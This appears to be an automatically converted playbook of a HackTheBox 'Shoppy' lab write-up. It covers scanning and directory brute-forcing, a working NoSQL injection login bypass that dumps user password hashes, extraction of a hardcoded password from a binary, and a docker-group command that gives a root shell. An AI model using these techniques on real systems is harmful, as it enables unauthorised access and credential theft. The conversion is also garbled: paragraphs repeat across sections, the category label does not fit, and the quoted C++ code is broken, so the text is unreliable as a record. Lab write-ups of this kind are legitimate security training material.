# Recon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-25FD2891F9539991`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/HackTheBox/Shoppy/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Shoppy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: osint

**Category:** `osint`
**Subcategory:** `username_investigation`
**Platform:** CTFs
**Difficulty:** 

## Description

First, we want to try some directory bruteforcing: gobuster dir -u shoppy.htb -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o init.dirs Second, we want to try some subdomain bruteforcng: gobuster vhost -u http://shoppy.htb -w /usr/share/wordlists/seclists/Discovery/DNS/combined_subdomains.txt --append-domain -t 200

## Concept

First, we want to try some directory bruteforcing: gobuster dir -u shoppy.htb -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o init.dirs Second, we want to try some subdomain bruteforcng: gobuster vhost -u http://shoppy.htb -w /usr/share/wordlists/seclists/Discovery/DNS/combined_subdomains.txt --append-domain -t 200

## Objective

Reproduce the documented solution for Recon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- gobuster
- NoSQLi
- Reverse Engineering

## Tools

nmap, gobuster, ffuf, burpsuite, sqlmap, strings, file, docker

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} -oN init.nmap

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2022-12-02 01:59 EST
Nmap scan report for {target_ip}
Host is up (0.12s latency).
Not shown: 998 closed ports
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
80/tcp open  http    nginx 1.23.1
|_http-server-header: nginx/1.23.1
|_http-title: Did not follow redirect to http://shoppy.htb
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 26.47 seconds

### analysis: gobuster

First, we want to try some directory bruteforcing: gobuster dir -u shoppy.htb -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o init.dirs Second, we want to try some subdomain bruteforcng: gobuster vhost -u http://shoppy.htb -w /usr/share/wordlists/seclists/Discovery/DNS/combined_subdomains.txt --append-domain -t 200

**Expected:** ===============================================================
Gobuster v3.3
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://shoppy.htb
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.3
[+] Timeout:                 10s
===============================================================
2022/12/02 02:02:41 Starting gobuster in directory enumeration mode
===============================================================
/images               (Status: 301) [Size: 179] [--> /images/]
/login                (Status: 200) [Size: 1074]
/admin                (Status: 302) [Size: 28] [--> /login]
/assets               (Status: 301) [Size: 179] [--> /assets/]
/css                  (Status: 301) [Size: 173] [--> /c
...
===============================================================
Gobuster v3.3
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
=======================================================

### analysis: NoSQLi

Trying a basic SQL injection with ' OR 1=1-- makes the page hang and eventually return a 504, which makes me think there could be a vulnerability there Sqlmap doesn't return anything of use, so I thought I'd look for NoSQL vulns There are tools for doing this automatically, but ffuf can also be used to fuzz common injection techniques: ffuf -u http://shoppy.htb/login -w /usr/share/seclists/Fuzzing/Databases/NoSQL.txt -request login.req Trying out the payloads, the following one works: admin' ||

**Expected:** :: Method           : POST
 :: URL              : http://shoppy.htb/login
 :: Wordlist         : FUZZ: /usr/share/seclists/Fuzzing/Databases/NoSQL.txt
 :: Header           : User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0
 :: Header           : Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
 :: Header           : Accept-Language: en-US,en;q=0.5
 :: Header           : Accept-Encoding: gzip, deflate
 :: Header           : Origin: http://shoppy.htb
 :: Header           : Referer: http://shoppy.htb/login
 :: Header           : Host: shoppy.htb
 :: Header           : Connection: close
 :: Header           : Upgrade-Insecure-Requests: 1
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Data             : username=FUZZ&password=FUZZ

 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,20
...
[{"_id":"62db0e93d6d6a999a66ee67a","username":"admin","password":"23c6877d9e2b564ef8b32c3a23de27b2"},{"_id":"62db0e93d6d6a999a66ee67b","username":"josh","password":"6ebcea65320589ca4f2f1ce0399759

### analysis: Reverse Engineering

Luckily, reversing this binary was not necessary. We can run rabin2 -z password-manager to see all data sections in the binary: One of the strings was "Sample". Luckily, this ended up being the password. This allows us to get the credentials: We are now the deploy user With this, we can cat out the source: Looks like breaking up the string stopped strings from working, but didn't really make it much harder.

Documented artifact:
Welcome to Josh password manager!
Please enter your master password: <REDACTED_SECRET>
Access granted! Here is creds !
Deploy Creds :
username: deploy
password: <REDACTED_SECRET>

**Expected:** [Strings]
nth paddr      vaddr      len size section type    string
―――――――――――――――――――――――――――――――――――――――――――――――――――――――――
0   0x00002010 0x00002010 33  34   .rodata ascii   Welcome to Josh password manager!
1   0x00002038 0x00002038 35  36   .rodata ascii   Please enter your master password: 
2   0x0000205d 0x0000205d 6   14   .rodata utf16le Sample
3   0x00002070 0x00002070 31  32   .rodata ascii   Access granted! Here is creds !
4   0x00002090 0x00002090 26  27   .rodata ascii   cat /home/deploy/creds.txt
5   0x000020b0 0x000020b0 47  48   .rodata ascii   Access denied! This incident will be reported !

### analysis: Reverse Engineering (command 2)

Luckily, reversing this binary was not necessary. We can run rabin2 -z password-manager to see all data sections in the binary: One of the strings was "Sample". Luckily, this ended up being the password. This allows us to get the credentials: We are now the deploy user With this, we can cat out the source: Looks like breaking up the string stopped strings from working, but didn't really make it much harder.

```cpp
#include 
#include 

int main() {
    std::cout > password;
    std::string master_password = "";
    master_password += "S";
    master_password += "a";
    master_password += "m";
    master_password += "p";
    master_password += "l";
    master_password += "e";
    if (password.compare(master_password) == 0) {
        std::cout << "Access granted! Here is creds !" << std::endl;
        system("cat /home/deploy/creds.txt");
        return 0;
    } else {
        std::cout << "Access denied! This incident will be reported !" << std::endl;
        return 1;
    }
```

**Expected:** [Strings]
nth paddr      vaddr      len size section type    string
―――――――――――――――――――――――――――――――――――――――――――――――――――――――――
0   0x00002010 0x00002010 33  34   .rodata ascii   Welcome to Josh password manager!
1   0x00002038 0x00002038 35  36   .rodata ascii   Please enter your master password: 
2   0x0000205d 0x0000205d 6   14   .rodata utf16le Sample
3   0x00002070 0x00002070 31  32   .rodata ascii   Access granted! Here is creds !
4   0x00002090 0x00002090 26  27   .rodata ascii   cat /home/deploy/creds.txt
5   0x000020b0 0x000020b0 47  48   .rodata ascii   Access denied! This incident will be reported !

### analysis: Docker

Running id shows us that the deploy user is in the docker group. As a result, we can mount the root directory and log in as root. I used this gtfobins command: This lets us become root and cat the root flag: <REDACTED_HASH>

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

**Expected:** shows us that the deploy user is in the docker group.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/HackTheBox/Shoppy/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Shoppy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
